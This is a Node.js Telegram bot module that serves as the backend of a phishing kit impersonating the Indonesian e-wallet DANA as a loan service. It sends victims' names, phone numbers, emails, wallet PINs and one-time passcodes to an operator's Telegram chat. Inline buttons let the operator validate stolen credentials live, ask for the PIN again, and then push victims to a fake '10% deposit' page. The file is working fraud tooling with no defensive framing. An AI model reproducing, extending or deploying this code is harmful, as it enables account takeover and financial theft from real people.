// telegram.js
require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');
const db = require('./db');

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

console.log('🔑 Bot token loaded:', BOT_TOKEN ? 'YES' : 'NO');
console.log('💬 Chat ID loaded:', CHAT_ID || 'MISSING');

const bot = new TelegramBot(BOT_TOKEN, {
  polling: { interval: 2000, autoStart: true, params: { timeout: 10 } },
  request: { agentOptions: { family: 4, keepAlive: true } }
});

bot.on('polling_error', (err) => {
  console.warn('⚠️ Telegram polling warning:', err.message);
});

console.log('🤖 Telegram listener active (DANA Indonesia)...');

async function sendApplicant(sessionId, data) {
  console.log('📤 sendApplicant → chat_id:', CHAT_ID);
  const text =
`🇮🇩 *NEW APPLICANT - DANA INDONESIA*
━━━━━━━━━━━━━━━
👤 Name: \`${data.fullName}\`
📱 Phone: \`+62 ${data.phone}\`
📧 Email: \`${data.email}\`
💰 Loan: \`Rp ${data.loanAmount}\`
📝 Purpose: \`${data.purpose}\`
🆔 Session: \`${sessionId}\`
━━━━━━━━━━━━━━━
_User waiting for PIN_`;

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, { parse_mode: 'Markdown' });
    console.log('✅ sendApplicant sent:', msg.message_id);
    db.updateSession(sessionId, { messageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendApplicant error:', e.message);
  }
}

async function sendPin(sessionId, phone, pin) {
  console.log('📤 sendPin → chat_id:', CHAT_ID);
  const text =
`🔐 *DANA INDONESIA - PIN VERIFICATION*
━━━━━━━━━━━━━━━
🌍 *Country Code:* +62
📱 *Phone:* \`${phone}\`
🔑 *PIN:* \`${pin}\`
🆔 Session: \`${sessionId}\``;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Valid', callback_data: `pin_valid_${sessionId}` },
      { text: '❌ Invalid', callback_data: `pin_invalid_${sessionId}` }
    ]]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    console.log('✅ sendPin sent:', msg.message_id);
    db.updateSession(sessionId, { pinMessageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendPin error:', e.message);
  }
}

async function sendOtp(sessionId, phone, otp) {
  console.log('📤 sendOtp → chat_id:', CHAT_ID);
  const text =
`🔢 *DANA INDONESIA - OTP VERIFICATION*
━━━━━━━━━━━━━━━
🌍 *Country Code:* +62
📱 *Phone:* \`${phone}\`
🔢 *OTP:* \`${otp}\`
🆔 Session: \`${sessionId}\``;

  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Complete', callback_data: `otp_complete_${sessionId}` }],
      [
        { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
        { text: '🔑 Ask PIN', callback_data: `otp_askpin_${sessionId}` }
      ]
    ]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    console.log('✅ sendOtp sent:', msg.message_id);
    db.updateSession(sessionId, { otpMessageId: msg.message_id });
  } catch (e) {
    console.error('❌ sendOtp error:', e.message);
  }
}

async function editMessage(messageId, text) {
  if (!messageId) return;
  try {
    await bot.editMessageText(text, {
      chat_id: CHAT_ID,
      message_id: messageId,
      parse_mode: 'Markdown'
    });
  } catch (e) { /* ignore */ }
}

bot.on('callback_query', async (query) => {
  const data = query.data || '';
  const answer = (text) => bot.answerCallbackQuery(query.id, { text }).catch(() => {});

  try {
    if (data.startsWith('pin_valid_')) {
      const id = data.replace('pin_valid_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'WAITING_OTP' });
        await editMessage(s.pinMessageId,
`✅ *PIN VALID*
━━━━━━━━━━━━━━━
📱 Phone: \`+62 ${s.phone}\`
⏳ User must enter 4-digit OTP`);
      }
      await answer('✅ PIN Valid');
    }
    else if (data.startsWith('pin_invalid_')) {
      const id = data.replace('pin_invalid_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'INVALID_PIN' });
        await editMessage(s.pinMessageId,
`❌ *INVALID PIN*
━━━━━━━━━━━━━━━
📱 Phone: \`+62 ${s.phone}\`
_User must re-enter PIN._`);
      }
      await answer('❌ PIN Invalid');
    }
    else if (data.startsWith('otp_complete_')) {
      const id = data.replace('otp_complete_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'COMPLETED', otpStatus: 'COMPLETED' });
        await editMessage(s.otpMessageId || s.messageId,
`✅ *LOAN APPROVED*
━━━━━━━━━━━━━━━
📱 Phone: \`+62 ${s.phone}\`
💰 Loan: \`Rp ${s.loanAmount}\`
💵 10% Deposit: \`Rp ${Math.round(s.loanAmount * 0.1)}\`
🎉 Applicant is now on the deposit page.`);
      }
      await answer('✅ OTP Complete');
    }
    else if (data.startsWith('otp_wrong_')) {
      const id = data.replace('otp_wrong_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'WAITING_OTP', otpStatus: 'WRONG', otp: null });
        await editMessage(s.otpMessageId || s.messageId,
`❌ *WRONG OTP*
━━━━━━━━━━━━━━━
📱 Phone: \`+62 ${s.phone}\`
⏳ Applicant must enter a new OTP...`);
      }
      await answer('❌ Wrong OTP');
    }
    else if (data.startsWith('otp_askpin_')) {
      const id = data.replace('otp_askpin_', '');
      const s = db.getSession(id);
      if (s) {
        db.updateSession(id, { stage: 'ASK_PIN', otpStatus: 'PENDING' });
        await editMessage(s.otpMessageId || s.messageId,
`🔑 *PIN REQUESTED*
━━━━━━━━━━━━━━━
📱 Phone: \`+62 ${s.phone}\`
_Applicant must re-enter PIN on website._`);
      }
      await answer('🔑 Ask PIN');
    }
  } catch (err) {
    console.error('Callback error:', err.message);
  }
});

module.exports = { bot, sendApplicant, sendPin, sendOtp };